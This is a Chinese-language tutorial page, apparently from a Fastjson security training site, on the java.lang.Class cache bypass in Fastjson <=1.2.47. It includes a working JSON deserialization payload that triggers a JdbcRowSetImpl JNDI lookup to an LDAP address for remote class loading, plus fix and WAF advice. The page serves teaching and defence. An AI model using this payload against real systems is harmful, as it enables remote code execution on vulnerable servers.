---
id: jndi-class-bypass
title: JNDI + Class 缓存绕过
category: AutoType
navLabel: JNDI+Class绕过
navOrder: 8
learnOrder: 11
difficulty: 入门
affected: "<=1.2.47"
scenario: jndi-class-bypass
versions: <=1.2.47
---

# JNDI + Class 缓存绕过

## 概览
利用 `java.lang.Class` 先把目标类缓存进 Fastjson 的 mappings，绕过黑名单检查；第二步用 `JdbcRowSetImpl` 触发 JNDI 查询，实现远程类加载。适用 <=1.2.47。

## 原理
- 1.2.25 起引入 `checkAutoType` 黑名单，但 `java.lang.Class` 可把目标类写入 `mappings` 缓存；
- 后续反序列化命中缓存时跳过黑名单，直接实例化 `JdbcRowSetImpl`；
- 设置 `dataSourceName` 为 LDAP/RMI 地址，触发 `autoCommit` → `connect()` → `InitialContext.lookup()`。

## 调用链
点击右上「🔗 查看调用链」逐层展开：入口 → Parser → checkAutoType → JdbcRowSetImpl → JNDI sink。

## Payload
```json
{
  "a": {"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},
  "b": {"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:1389/Exploit","autoCommit":true}
}
```

## 检测与修复
升级到 1.2.48+ 并开启 safeMode；禁止 autoType；WAF 关注 `@type` 与 `dataSourceName` 组合。
